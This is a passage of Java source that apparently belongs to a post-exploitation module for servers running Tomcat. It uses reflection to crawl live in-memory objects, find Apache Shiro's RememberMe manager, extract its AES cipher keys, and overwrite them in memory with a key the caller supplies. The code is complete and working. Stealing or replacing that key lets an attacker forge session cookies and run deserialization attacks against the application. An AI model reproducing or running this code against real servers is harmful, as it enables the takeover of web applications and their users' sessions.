    private static void traceTomcatThread(Thread thread, List roots) {
        Object target = getFieldValue(thread, "target");
        if (target == null) return;
        roots.add(target);
        Object endpoint = getFieldValue(target, "endpoint");
        if (endpoint == null) endpoint = getFieldValue(target, "this$0");
        if (endpoint == null) endpoint = target;
        roots.add(endpoint);
        Object handler = getFieldValue(endpoint, "handler");
        if (handler == null) handler = invokeNoArg(endpoint, "getHandler");
        if (handler != null) roots.add(handler);
        Object global = handler != null ? getFieldValue(handler, "global") : null;
        if (global == null && handler != null) global = invokeNoArg(handler, "getGlobal");
        if (global != null) roots.add(global);
        Object processorsValue = global != null ? getFieldValue(global, "processors") : null;
        if (!(processorsValue instanceof List)) return;
        List processors = (List) processorsValue;
        int limit = Math.min(processors.size(), 512);
        for (int i = 0; i < limit; i++) {
            Object processor = processors.get(i);
            if (processor == null) continue;
            roots.add(processor);
            Object request = getFieldValue(processor, "req");
            if (request == null) continue;
            roots.add(request);
            Object connectorRequest = invokeGetNote(request, 1);
            if (connectorRequest != null) roots.add(connectorRequest);
        }
    }

    private static Object invokeGetNote(Object request, int note) {
        if (request == null) return null;
        try {
            Method method = findMethodInHierarchy(
                request.getClass(), "getNote", new Class[]{Integer.TYPE}, true);
            if (method == null) {
                method = findMethodInHierarchy(
                    request.getClass(), "getNote", new Class[]{Integer.TYPE}, false);
            }
            if (method != null) {
                return method.invoke(request, new Object[]{new Integer(note)});
            }
        } catch (Throwable ignored) {
        }
        try {
            Field notesField = findFieldInHierarchy(request.getClass(), "notes");
            if (notesField != null) {
                Object notes = notesField.get(request);
                if (notes != null && notes.getClass().isArray()
                        && Array.getLength(notes) > note) {
                    return Array.get(notes, note);
                }
            }
        } catch (Throwable ignored) {
        }
        return null;
    }

    private static List tomcatStaticRoots(List loaders) {
        List roots = new ArrayList();
        Class registryClass = loadClassFromLoaders(loaders, "org.apache.tomcat.util.modeler.Registry");
        if (registryClass == null) return roots;
        Object registry = invokeStaticQuiet(
            registryClass, "getRegistry", new Class[]{Object.class, Object.class},
            new Object[]{null, null});
        if (registry == null) {
            registry = invokeStaticQuiet(
                registryClass, "getRegistry", new Class[]{Object.class}, new Object[]{null});
        }
        if (registry == null) return roots;
        Object serverValue = invokeNoArg(registry, "getMBeanServer");
        if (!(serverValue instanceof MBeanServer)) return roots;
        MBeanServer server = (MBeanServer) serverValue;
        IdentityHashMap seenResources = new IdentityHashMap();
        String[] patterns = new String[]{"Catalina:*", "Tomcat:*", "*:*"};
        for (int p = 0; p < patterns.length && roots.size() < 2048; p++) {
            try {
                ObjectName pattern = new ObjectName(patterns[p]);
                java.util.Set names = server.queryNames(pattern, null);
                Iterator it = names.iterator();
                while (it.hasNext() && roots.size() < 2048) {
                    ObjectName name = (ObjectName) it.next();
                    String domain = name.getDomain();
                    if (domain.indexOf("java.") == 0
                            || domain.indexOf("jdk.") == 0
                            || domain.indexOf("com.sun.") == 0
                            || "JMImplementation".equals(domain)) {
                        continue;
                    }
                    Object resource = null;
                    try {
                        resource = server.getAttribute(name, "managedResource");
                    } catch (Throwable ignored) {
                    }
                    if (resource == null) {
                        try {
                            resource = server.invoke(
                                name, "getManagedResource", NO_ARGS, new String[0]);
                        } catch (Throwable ignored) {
                        }
                    }
                    if (resource != null && !(resource instanceof String)
                            && !seenResources.containsKey(resource)) {
                        seenResources.put(resource, Boolean.TRUE);
                        roots.add(resource);
                    }
                }
            } catch (Throwable ignored) {
            }
        }
        return roots;
    }

    private static void addTomcatStaticRoots(List loaders, List roots) {
        roots.addAll(tomcatStaticRoots(loaders));
    }

    private static Object[] createFindings() {
        return new Object[]{
            new ArrayList(),
            new ArrayList(),
            new ArrayList(),
            new ArrayList(),
            new ArrayList(),
            new ArrayList()
        };
    }

    private static void mergeUnique(List destination, List source, IdentityHashMap seen) {
        for (int i = 0; i < source.size(); i++) {
            Object value = source.get(i);
            if (value == null || seen.containsKey(value)) continue;
            seen.put(value, Boolean.TRUE);
            destination.add(value);
        }
    }

    private static void scanGraph(List roots, Object[] findings, StringBuffer local,
                                  int maxDepth, int maxObjects) {
        IdentityHashMap seen = new IdentityHashMap();
        List queue = new ArrayList();
        List depths = new ArrayList();
        for (int i = 0; i < roots.size(); i++) {
            enqueueGraphObject(roots.get(i), 0, queue, depths, seen);
        }
        int head = 0;
        int inspected = 0;
        while (head < queue.size() && inspected < maxObjects) {
            Object current = queue.get(head);
            int depth = ((Integer) depths.get(head)).intValue();
            head++;
            inspected++;
            try {
                inspectGraphObject(current, findings);
                boolean container = current instanceof Map
                    || current instanceof Collection
                    || current.getClass().isArray();
                if (depth >= maxDepth
                        || (!container && shouldSkipTraversal(current.getClass()))) {
                    continue;
                }
                expandGraphObject(current, depth, queue, depths, seen);
            } catch (Throwable ignored) {
            }
        }
    }

    private static void enqueueGraphObject(Object value, int depth, List queue, List depths,
                                           IdentityHashMap seen) {
        if (value == null || seen.containsKey(value)) return;
        Class type = value.getClass();
        if (type.isPrimitive() || isSimpleGraphValue(value)) return;
        if (seen.size() >= MAX_GRAPH_OBJECTS * 4) return;
        seen.put(value, Boolean.TRUE);
        queue.add(value);
        depths.add(new Integer(depth));
    }

    private static boolean isSimpleGraphValue(Object value) {
        if (value == null) return true;
        if (value instanceof String || value instanceof Number || value instanceof Boolean
                || value instanceof Character || value instanceof Class
                || value instanceof Enum) {
            return true;
        }
        return false;
    }

    private static void inspectGraphObject(Object value, Object[] findings) {
        if (value instanceof ClassLoader) {
            ((List) findings[FINDING_CLASS_LOADERS]).add(value);
            return;
        }
        if (isServletContext(value)) {
            addUniqueObject((List) findings[FINDING_SERVLET_CONTEXTS], value);
        }
        if (isSpringContext(value)) {
            addUniqueObject((List) findings[FINDING_SPRING_CONTEXTS], value);
        }
        if (isWebEnvironment(value)) {
            addUniqueObject((List) findings[FINDING_WEB_ENVIRONMENTS], value);
        }
        if (isRememberMeManager(value)) {
            addUniqueObject((List) findings[FINDING_REMEMBER_ME_MANAGERS], value);
        }
        if (isSecurityManager(value)) {
            addUniqueObject((List) findings[FINDING_SECURITY_MANAGERS], value);
        }
        if (!(value instanceof ClassLoader)) {
            Object servletContext = servletContextFromObject(value, 0);
            if (servletContext != null) {
                addUniqueObject((List) findings[FINDING_SERVLET_CONTEXTS], servletContext);
            }
        }
    }

    private static void addUniqueObject(List list, Object value) {
        for (int i = 0; i < list.size(); i++) {
            if (list.get(i) == value) return;
        }
        list.add(value);
    }

    private static void expandGraphObject(Object value, int depth, List queue, List depths,
                                          IdentityHashMap seen) {
        Class type = value.getClass();
        if (value instanceof Thread) {
            Object target = getFieldValue(value, "target");
            if (target != null) {
                enqueueGraphObject(target, depth + 1, queue, depths, seen);
            }
            Object threadLocals = getFieldValue(value, "threadLocals");
            if (threadLocals != null) {
                enqueueGraphObject(threadLocals, depth + 1, queue, depths, seen);
            }
            return;
        }
        if (value instanceof Map) {
            Map map = (Map) value;
            if (map.size() <= MAX_MAP_ENTRIES) {
                Iterator it = map.entrySet().iterator();
                while (it.hasNext()) {
                    Map.Entry entry = (Map.Entry) it.next();
                    enqueueGraphObject(entry.getKey(), depth + 1, queue, depths, seen);
                    enqueueGraphObject(entry.getValue(), depth + 1, queue, depths, seen);
                }
            }
            return;
        }
        if (value instanceof Collection) {
            Collection collection = (Collection) value;
            if (collection.size() <= MAX_COLLECTION_ENTRIES) {
                Iterator it = collection.iterator();
                while (it.hasNext()) {
                    enqueueGraphObject(it.next(), depth + 1, queue, depths, seen);
                }
            }
            return;
        }
        if (type.isArray()) {
            if (type.getComponentType().isPrimitive()) return;
            int length = Array.getLength(value);
            if (length > MAX_ARRAY_ENTRIES) return;
            for (int i = 0; i < length; i++) {
                enqueueGraphObject(Array.get(value, i), depth + 1, queue, depths, seen);
            }
            return;
        }
        Class current = type;
        while (current != null && current != Object.class) {
            Field[] fields;
            try {
                fields = current.getDeclaredFields();
            } catch (Throwable ignored) {
                current = current.getSuperclass();
                continue;
            }
            for (int i = 0; i < fields.length; i++) {
                Field field = fields[i];
                try {
                    if (Modifier.isStatic(field.getModifiers())) continue;
                    makeAccessible(field);
                    Object fieldValue = field.get(value);
                    enqueueGraphObject(fieldValue, depth + 1, queue, depths, seen);
                } catch (Throwable ignored) {
                }
            }
            current = current.getSuperclass();
        }
    }

    private static boolean shouldSkipTraversal(Class type) {
        if (type == null) return true;
        if (type == Class.class || ClassLoader.class.isAssignableFrom(type)) return true;
        String name = type.getName();
        if (name.indexOf("java.lang.reflect.") == 0
                || name.indexOf("java.lang.invoke.") == 0
                || name.indexOf("java.lang.management.") == 0
                || name.indexOf("java.util.concurrent.") == 0
                || name.indexOf("java.nio.") == 0
                || name.indexOf("java.io.") == 0
                || name.indexOf("java.net.") == 0
                || name.indexOf("sun.") == 0
                || name.indexOf("jdk.") == 0
                || name.indexOf("org.apache.juli.") == 0
                || name.indexOf("org.slf4j.") == 0
                || name.indexOf("ch.qos.logback.") == 0
                || name.indexOf("org.apache.tomcat.util.http.") == 0
                || name.indexOf("org.apache.tomcat.util.buf.") == 0) {
            return true;
        }
        if (name.indexOf("java.lang.") == 0
                && name.indexOf("java.lang.ThreadLocal$") != 0
                && type != Thread.class
                && type != Object.class) {
            return true;
        }
        return false;
    }

    private static boolean isServletContext(Object value) {
        return value != null
            && (extendsOrImplements(value.getClass(), "javax.servlet.ServletContext")
                || extendsOrImplements(value.getClass(), "jakarta.servlet.ServletContext"));
    }

    private static boolean isSpringContext(Object value) {
        return value != null
            && extendsOrImplements(value.getClass(), "org.springframework.web.context.WebApplicationContext");
    }

    private static boolean isWebEnvironment(Object value) {
        return value != null
            && (extendsOrImplements(value.getClass(), "org.apache.shiro.web.env.WebEnvironment")
                || value.getClass().getName().indexOf("WebEnvironment") >= 0);
    }

    private static boolean isSecurityManager(Object value) {
        return value != null
            && (extendsOrImplements(value.getClass(), "org.apache.shiro.mgt.SecurityManager")
                || extendsOrImplements(value.getClass(), "org.apache.shiro.web.mgt.WebSecurityManager"));
    }

    private static boolean isRememberMeManager(Object value) {
        return value != null
            && (extendsOrImplements(value.getClass(), "org.apache.shiro.mgt.RememberMeManager")
                || value.getClass().getName().indexOf("CookieRememberMeManager") >= 0);
    }

    private static boolean extendsOrImplements(Class type, String className) {
        List queue = new ArrayList();
        IdentityHashMap seen = new IdentityHashMap();
        queue.add(type);
        int head = 0;
        while (head < queue.size() && head < 128) {
            Object item = queue.get(head++);
            if (!(item instanceof Class)) continue;
            Class current = (Class) item;
            if (seen.containsKey(current)) continue;
            seen.put(current, Boolean.TRUE);
            if (className.equals(current.getName())) return true;
            Class parent = current.getSuperclass();
            if (parent != null) queue.add(parent);
            Class[] interfaces = current.getInterfaces();
            for (int i = 0; i < interfaces.length; i++) queue.add(interfaces[i]);
        }
        return false;
    }

    private static Object servletContextFromObject(Object value, int depth) {
        if (value == null || depth > 3) return null;
        if (isServletContext(value)) return value;
        if (value instanceof ClassLoader || value instanceof Class) return null;
        Object direct = invokeNoArg(value, "getServletContext");
        if (isServletContext(direct)) return direct;
        Object fieldValue = getFieldValue(value, "servletContext");
        if (isServletContext(fieldValue)) return fieldValue;
        if (extendsOrImplements(value.getClass(), "javax.servlet.http.HttpServletRequest")
                || extendsOrImplements(value.getClass(), "jakarta.servlet.http.HttpServletRequest")
                || value.getClass().getName().indexOf("catalina.connector.Request") >= 0) {
            Object context = invokeNoArg(value, "getContext");
            Object nested = servletContextFromObject(context, depth + 1);
            if (nested != null) return nested;
        }
        Object webRequest = invokeNoArg(value, "getWebRequest");
        Object nested = servletContextFromObject(webRequest, depth + 1);
        if (nested != null) return nested;
        Object request = invokeNoArg(value, "getRequest");
        return servletContextFromObject(request, depth + 1);
    }

    private static void addCandidateLoaderFromObject(List loaders, ClassLoader loader) {
        if (loader == null || loaders.size() >= MAX_CANDIDATE_LOADERS) return;
        for (int i = 0; i < loaders.size(); i++) {
            if (loaders.get(i) == loader) return;
        }
        loaders.add(loader);
    }

    private static void handleShow(Map out) throws Throwable {
        Object[] ctx = resolveRememberMeManager(out);
        if (ctx == null) return;
        Object securityManager = ctx[0];
        Object manager = ctx[1];

        Object[] encInfo = readCipherKey(manager, "getEncryptionCipherKey", "encryptionCipherKey");
        Object[] decInfo = readCipherKey(manager, "getDecryptionCipherKey", "decryptionCipherKey");
        byte[] encKey = (byte[]) encInfo[0];
        byte[] decKey = (byte[]) decInfo[0];
        String source = encKey != null ? (String) encInfo[1]
            : (decKey != null ? (String) decInfo[1] : null);

        if (encKey == null && decKey == null) {
            Object[] cipherInfo = readCipherKey(manager, "getCipherKey", "cipherKey");
            byte[] cipherKey = (byte[]) cipherInfo[0];
            if (cipherKey != null) {
                encKey = cipherKey;
                decKey = cipherKey;
                source = (String) cipherInfo[1];
            }
        }

        if (encKey == null && decKey == null) {
            setErr(out, "shiro_key_not_found",
                "RememberMeManager " + manager.getClass().getName()
                + " exposes no non-null encryption, decryption, or cipher key"
                + " (a custom manager may store the key elsewhere)");
            return;
        }

        byte[] display = encKey != null ? encKey : decKey;
        putKeyReport(out, securityManager, manager, display, encKey, decKey, source);
        out.put("in_memory", "1");
        out.put("notes", NOTES);
    }

    private static void putKeyReport(Map out, Object securityManager, Object manager,
                                     byte[] display, byte[] encKey, byte[] decKey, String source) {
        out.put("ok", "1");
        out.put("manager_class", manager.getClass().getName());
        out.put("security_manager_class",
            securityManager != null ? securityManager.getClass().getName() : "");
        out.put("key_hex", hexEncode(display));
        out.put("key_base64", base64Encode(display));
        out.put("key_length", String.valueOf(display.length));
        out.put("encryption_key_hex", encKey != null ? hexEncode(encKey) : "");
        out.put("decryption_key_hex", decKey != null ? hexEncode(decKey) : "");
        out.put("key_source", source != null ? source : "");
    }

    private static Object[] readCipherKey(Object manager, String getterName,
                                          String fieldName) throws Throwable {
        Throwable getterFailure = null;
        Method getter = null;
        try {
            getter = findMethodInHierarchy(manager.getClass(), getterName, NO_PARAM_TYPES, true);
            if (getter == null) {
                getter = findMethodInHierarchy(manager.getClass(), getterName, NO_PARAM_TYPES, false);
            }
        } catch (Throwable t) {
            getterFailure = unwrapThrowable(t);
        }
        if (getter != null) {
            try {
                Object value = getter.invoke(manager, NO_ARGS);
                if (value instanceof byte[]) {
                    return new Object[]{value, getterName};
                }
            } catch (Throwable t) {
                getterFailure = unwrapThrowable(t);
            }
        }

        Field field = null;
        try {
            field = findFieldInHierarchy(manager.getClass(), fieldName);
        } catch (Throwable t) {
            if (getterFailure == null) getterFailure = unwrapThrowable(t);
        }
        if (field != null) {
            try {
                Object value = field.get(manager);
                if (value instanceof byte[]) {
                    return new Object[]{value, "field:" + fieldName};
                }
            } catch (Throwable t) {
                if (getterFailure == null) getterFailure = unwrapThrowable(t);
            }
        }

        if (getterFailure != null) throw getterFailure;
        return new Object[]{null, null};
    }

    private static void handleSet(Map out, byte[] newKey) throws Throwable {
        Object[] ctx = resolveRememberMeManager(out);
        if (ctx == null) return;
        Object securityManager = ctx[0];
        Object manager = ctx[1];
        Class managerClass = manager.getClass();

        Method encSetter = findSetter(managerClass, "setEncryptionCipherKey");
        Method decSetter = findSetter(managerClass, "setDecryptionCipherKey");
        Field encField = findFieldInHierarchy(managerClass, "encryptionCipherKey");
        Field decField = findFieldInHierarchy(managerClass, "decryptionCipherKey");

        if (encSetter == null && decSetter == null && encField == null && decField == null) {
            setErr(out, "shiro_key_not_writable",
                "RememberMeManager " + managerClass.getName()
                + " exposes no setEncryptionCipherKey/setDecryptionCipherKey byte[] setter"
                + " and no encryptionCipherKey/decryptionCipherKey field");
            return;
        }

        StringBuffer writeSource = new StringBuffer();
        StringBuffer writeErrors = new StringBuffer();
        if (encSetter == null && encField == null) {
            appendWriteInfo(writeErrors, "no setEncryptionCipherKey(byte[]) setter or encryptionCipherKey field");
        }
        if (decSetter == null && decField == null) {
            appendWriteInfo(writeErrors, "no setDecryptionCipherKey(byte[]) setter or decryptionCipherKey field");
        }
        writeCipherKeySide(manager, encSetter, encField, newKey, writeSource, writeErrors);
        writeCipherKeySide(manager, decSetter, decField, newKey, writeSource, writeErrors);

        Object[] encInfo = readCipherKey(manager, "getEncryptionCipherKey", "encryptionCipherKey");
        Object[] decInfo = readCipherKey(manager, "getDecryptionCipherKey", "decryptionCipherKey");
        byte[] encNow = (byte[]) encInfo[0];
        byte[] decNow = (byte[]) decInfo[0];
        if (encNow == null || decNow == null
                || !Arrays.equals(encNow, newKey) || !Arrays.equals(decNow, newKey)) {
            String msg = "Shiro cipher key update did not verify: expected " + hexEncode(newKey)
                + ", encryption=" + (encNow != null ? hexEncode(encNow) : "<null>")
                + ", decryption=" + (decNow != null ? hexEncode(decNow) : "<null>");
            if (writeErrors.length() > 0) msg = msg + "; write errors: " + writeErrors.toString();
            setErr(out, "shiro_key_update_failed", msg);
            return;
        }

        String source = encInfo[1] != null ? (String) encInfo[1] : (String) decInfo[1];
        putKeyReport(out, securityManager, manager, newKey, encNow, decNow, source);
        out.put("modified", "1");
        out.put("in_memory", "1");
        if (writeSource.length() > 0) out.put("write_source", writeSource.toString());
        out.put("notes", NOTES);
    }

    private static Method findSetter(Class cls, String name) {
        Class[] params = new Class[]{byte[].class};
        Method method = findMethodInHierarchy(cls, name, params, true);
        if (method == null) method = findMethodInHierarchy(cls, name, params, false);
        return method;
    }

    private static void writeCipherKeySide(Object manager, Method setter, Field field, byte[] newKey,
                                           StringBuffer writeSource, StringBuffer writeErrors) {
        boolean setterCompleted = false;
        if (setter != null) {
            try {
                setter.invoke(manager, new Object[]{copyBytes(newKey)});
                setterCompleted = true;
                appendWriteInfo(writeSource, "setter:" + setter.getName());
            } catch (Throwable t) {
                appendWriteInfo(writeErrors,
                    "setter:" + setter.getName() + " threw " + describeThrowable(t));
            }
        }
        if (setterCompleted) return;
        if (field != null) {
            try {
                field.set(manager, copyBytes(newKey));
                appendWriteInfo(writeSource, "field:" + field.getName());
            } catch (Throwable t) {
                appendWriteInfo(writeErrors,
                    "field:" + field.getName() + " threw " + describeThrowable(t));
            }
        }
    }

    private static void appendWriteInfo(StringBuffer sb, String text) {
        if (sb.length() > 0) sb.append("; ");
        sb.append(text);
    }

    private static byte[] copyBytes(byte[] src) {
        return (byte[]) src.clone();
    }

    private static Method findMethodInHierarchy(Class cls, String name, Class[] paramTypes,
                                                boolean publicOnly) {
        Class current = cls;
        while (current != null) {
            try {
                Method method = current.getDeclaredMethod(name, paramTypes);
                if (!publicOnly || Modifier.isPublic(method.getModifiers())) {
                    makeAccessible(method);
                    return method;
                }
            } catch (NoSuchMethodException ignored) {
            }
            Method interfaceMethod = findInterfaceMethod(current, name, paramTypes, publicOnly);
            if (interfaceMethod != null) return interfaceMethod;
            current = current.getSuperclass();
        }
        return null;
    }

    private static Method findInterfaceMethod(Class cls, String name, Class[] paramTypes,
                                              boolean publicOnly) {
        Class[] interfaces = cls.getInterfaces();
        for (int i = 0; i < interfaces.length; i++) {
            Class iface = interfaces[i];
            try {
                Method method = iface.getDeclaredMethod(name, paramTypes);
                if (!publicOnly || Modifier.isPublic(method.getModifiers())) {
                    makeAccessible(method);
                    return method;
                }
            } catch (NoSuchMethodException ignored) {
            }
            Method nested = findInterfaceMethod(iface, name, paramTypes, publicOnly);
            if (nested != null) return nested;
        }
        return null;
    }

    private static Method findStaticSingleArgumentMethod(Class cls, String name, Object argument,
                                                         boolean publicOnly) {
        Class current = cls;
        while (current != null) {
            Method[] methods;
            try {
                methods = current.getDeclaredMethods();
            } catch (Throwable ignored) {
                methods = new Method[0];
            }
            for (int i = 0; i < methods.length; i++) {
                Method method = methods[i];
                if (!name.equals(method.getName())) continue;
                if (!Modifier.isStatic(method.getModifiers())) continue;
                Class[] params = method.getParameterTypes();
                if (params.length != 1 || !params[0].isInstance(argument)) continue;
                if (!publicOnly || Modifier.isPublic(method.getModifiers())) {
                    makeAccessible(method);
                    return method;
                }
            }
            current = current.getSuperclass();
        }
        return null;
    }

    private static Field findFieldInHierarchy(Class cls, String name) {
        Class current = cls;
        while (current != null) {
            try {
                Field field = current.getDeclaredField(name);
                makeAccessible(field);
                return field;
            } catch (NoSuchFieldException ignored) {
            }
            current = current.getSuperclass();
        }
        return null;
    }

    private static Object getFieldValue(Object target, String name) {
        if (target == null) return null;
        try {
            Field field = findFieldInHierarchy(target.getClass(), name);
            if (field == null) return null;
            return field.get(target);
        } catch (Throwable ignored) {
            return null;
        }
    }

    private static Object invokeNoArg(Object target, String name) {
        if (target == null) return null;
        try {
            Method method = findMethodInHierarchy(target.getClass(), name, NO_PARAM_TYPES, true);
            if (method == null) {
                method = findMethodInHierarchy(target.getClass(), name, NO_PARAM_TYPES, false);
            }
            if (method == null || Modifier.isStatic(method.getModifiers())) return null;
            return method.invoke(target, NO_ARGS);
        } catch (Throwable ignored) {
            return null;
        }
    }

    private static Object invokeStaticNoArgs(Class type, String name) {
        if (type == null) return null;
        try {
            Method method = findMethodInHierarchy(type, name, NO_PARAM_TYPES, true);
            if (method == null) method = findMethodInHierarchy(type, name, NO_PARAM_TYPES, false);
            if (method == null || !Modifier.isStatic(method.getModifiers())) return null;
            return method.invoke(null, NO_ARGS);
        } catch (Throwable ignored) {
            return null;
        }
    }

    private static Object invokeStaticQuiet(Class type, String name, Class[] paramTypes,
                                            Object[] args) {
        if (type == null) return null;
        try {
            Method method = findMethodInHierarchy(type, name, paramTypes, true);
            if (method == null) method = findMethodInHierarchy(type, name, paramTypes, false);
            if (method == null || !Modifier.isStatic(method.getModifiers())) return null;
            return method.invoke(null, args);
        } catch (Throwable ignored) {
            return null;
        }
    }

    private static Object invokeSingleArgumentStatic(Class type, String name, Object argument) {
        if (type == null) return null;
        Method method = findStaticSingleArgumentMethod(type, name, argument, true);
        if (method == null) {
            method = findStaticSingleArgumentMethod(type, name, argument, false);
        }
        if (method == null || !Modifier.isStatic(method.getModifiers())) return null;
        try {
            return method.invoke(null, new Object[]{argument});
        } catch (Throwable ignored) {
            return null;
        }
    }

    private static Object invokeMethodQuiet(Object target, String name, Class[] paramTypes,
                                            Object[] args) {
        if (target == null) return null;
        try {
            Method method = findMethodInHierarchy(target.getClass(), name, paramTypes, true);
            if (method == null) method = findMethodInHierarchy(target.getClass(), name, paramTypes, false);
            if (method == null || Modifier.isStatic(method.getModifiers())) return null;
            return method.invoke(target, args);
        } catch (Throwable ignored) {
            return null;
        }
    }

    private static void makeAccessible(AccessibleObject obj) {
        if (obj == null) return;
        try {
            obj.setAccessible(true);
        } catch (Throwable ignored) {
        }
    }

    private static Throwable unwrapThrowable(Throwable t) {
        Throwable current = t;
        int depth = 0;
        while (current instanceof InvocationTargetException && depth < 16) {
            Throwable target = ((InvocationTargetException) current).getTargetException();
            if (target == null || target == current) break;
            current = target;
            depth++;
        }
        return current;
    }

    private static String describeThrowable(Throwable t) {
        Throwable unwrapped = unwrapThrowable(t);
        String name = unwrapped.getClass().getName();
        String message = unwrapped.getMessage();
        if (message != null && message.length() > 0) return name + ": " + message;
        return name;
    }

    private static void appendFailure(StringBuffer failures, String path, String detail) {
        if (failures.length() >= 4096) return;
        if (failures.length() > 0) failures.append("; ");
        failures.append(path).append(": ");
        if (detail == null || detail.length() == 0) {
            failures.append("not detected");
        } else {
            int limit = Math.min(detail.length(), 600);
            failures.append(detail.substring(0, limit));
            if (detail.length() > limit) failures.append("...");
        }
    }

    private static Object[] parseKeyInput(String raw) {
        String s = raw != null ? raw.trim() : "";
        if (s.length() == 0) {
            return new Object[]{null,
                "key is required for action set; pass hex or Base64 in 'key' or 'new_key'"};
        }
        byte[] decoded;
        if (isEvenLengthHex(s)) {
            decoded = hexDecode(s);
        } else {
            decoded = base64Decode(s);
        }
        if (decoded == null) {
            return new Object[]{null,
                "key must be even-length hex or standard Base64 (RFC 4648 with padding)"};
        }
        if (decoded.length != 16 && decoded.length != 24 && decoded.length != 32) {
            return new Object[]{null,
                "AES key must be 16, 24, or 32 bytes; decoded " + decoded.length + " bytes"};
        }
        return new Object[]{decoded, null};
    }

    private static boolean isEvenLengthHex(String s) {
        if (s == null || s.length() == 0 || (s.length() % 2) != 0) return false;
        for (int i = 0; i < s.length(); i++) {
            if (hexValue(s.charAt(i)) < 0) return false;
        }
        return true;
    }

    private static int hexValue(char c) {
        if (c >= '0' && c <= '9') return c - '0';
        if (c >= 'a' && c <= 'f') return c - 'a' + 10;
        if (c >= 'A' && c <= 'F') return c - 'A' + 10;
        return -1;
    }

    private static String hexEncode(byte[] data) {
        if (data == null) return "";
        char[] chars = new char[data.length * 2];
        for (int i = 0; i < data.length; i++) {
            int value = data[i] & 0xff;
            chars[i * 2] = HEX_CHARS[value >>> 4];
            chars[i * 2 + 1] = HEX_CHARS[value & 0x0f];
        }
        return new String(chars);
    }

    private static byte[] hexDecode(String s) {
        if (s == null || (s.length() % 2) != 0) return null;
        int length = s.length() / 2;
        byte[] out = new byte[length];
        for (int i = 0; i < length; i++) {
            int high = hexValue(s.charAt(i * 2));
            int low = hexValue(s.charAt(i * 2 + 1));
            if (high < 0 || low < 0) return null;
            out[i] = (byte) ((high << 4) | low);
        }
        return out;
    }

    private static String base64Encode(byte[] data) {
        if (data == null) return "";
        StringBuffer sb = new StringBuffer(((data.length + 2) / 3) * 4);
        int i = 0;
        while (i + 2 < data.length) {
            int n = ((data[i] & 0xff) << 16)
                | ((data[i + 1] & 0xff) << 8)
                | (data[i + 2] & 0xff);
            sb.append(B64_CHARS[(n >>> 18) & 63]);
            sb.append(B64_CHARS[(n >>> 12) & 63]);
            sb.append(B64_CHARS[(n >>> 6) & 63]);
            sb.append(B64_CHARS[n & 63]);
            i += 3;
        }
        int rem = data.length - i;
        if (rem == 1) {
            int n = (data[i] & 0xff) << 16;
            sb.append(B64_CHARS[(n >>> 18) & 63]);
            sb.append(B64_CHARS[(n >>> 12) & 63]);
            sb.append("==");
        } else if (rem == 2) {
            int n = ((data[i] & 0xff) << 16) | ((data[i + 1] & 0xff) << 8);
            sb.append(B64_CHARS[(n >>> 18) & 63]);
            sb.append(B64_CHARS[(n >>> 12) & 63]);
            sb.append(B64_CHARS[(n >>> 6) & 63]);
            sb.append('=');
        }
        return sb.toString();
    }

    private static int base64Value(char c) {
        if (c >= 'A' && c <= 'Z') return c - 'A';
        if (c >= 'a' && c <= 'z') return c - 'a' + 26;
        if (c >= '0' && c <= '9') return c - '0' + 52;
        if (c == '+') return 62;
        if (c == '/') return 63;
        return -1;
    }

    private static byte[] base64Decode(String s) {
        if (s == null) return null;
        int length = s.length();
        if (length == 0 || (length % 4) != 0) return null;
        int pad = 0;
        while (pad < 2 && length - 1 - pad >= 0 && s.charAt(length - 1 - pad) == '=') pad++;
        int dataLength = length - pad;
        if (dataLength <= 0) return null;
        for (int i = 0; i < dataLength; i++) {
            if (s.charAt(i) == '=') return null;
        }
        if (pad == 1 && (dataLength % 4) != 3) return null;
        if (pad == 2 && (dataLength % 4) != 2) return null;
        if (pad == 0 && (dataLength % 4) != 0) return null;
        int outLength = (length / 4) * 3 - pad;
        if (outLength < 0) return null;
        byte[] out = new byte[outLength];
        int outPosition = 0;
        for (int i = 0; i < length; i += 4) {
            int v0 = base64Value(s.charAt(i));
            int v1 = base64Value(s.charAt(i + 1));
            if (v0 < 0 || v1 < 0) return null;
            int v2 = 0;
            int v3 = 0;
            char c2 = s.charAt(i + 2);
            char c3 = s.charAt(i + 3);
            if (c2 != '=') {
                v2 = base64Value(c2);
                if (v2 < 0) return null;
            }
            if (c3 != '=') {
                v3 = base64Value(c3);
                if (v3 < 0) return null;
            }
            int groupDataChars = dataLength - i;
            if (groupDataChars > 4) groupDataChars = 4;
            if (groupDataChars < 2) return null;
            if (groupDataChars == 2 && (v1 & 0x0f) != 0) return null;
            if (groupDataChars == 3 && (v2 & 0x03) != 0) return null;
            int n = (v0 << 18) | (v1 << 12) | (v2 << 6) | v3;
            if (outPosition < outLength) out[outPosition++] = (byte) ((n >>> 16) & 0xff);
            if (outPosition < outLength) out[outPosition++] = (byte) ((n >>> 8) & 0xff);
            if (outPosition < outLength) out[outPosition++] = (byte) (n & 0xff);
        }
        if (outPosition != outLength) return null;
        return out;
    }

    private static String argStr(Map args, String key, String defaultValue) {
        if (args == null) return defaultValue;
        Object value = args.get(key);
        if (value == null) return defaultValue;
        if (value instanceof byte[]) {
            try {
                return new String((byte[]) value, "UTF-8");
            } catch (Throwable ignored) {
                return "";
            }
        }
        return String.valueOf(value);
    }

    private static void setErr(Map out, String code, String message) {
        out.put("ok", "0");
        out.put("error_code", code);
        String text = message != null ? message : code;
        out.put("error_message", capMessage(text));
    }

    private static String capMessage(String message) {
        if (message == null) return "";
        if (message.length() <= MAX_ERROR_MESSAGE) return message;
        return message.substring(0, MAX_ERROR_MESSAGE);
    }
}
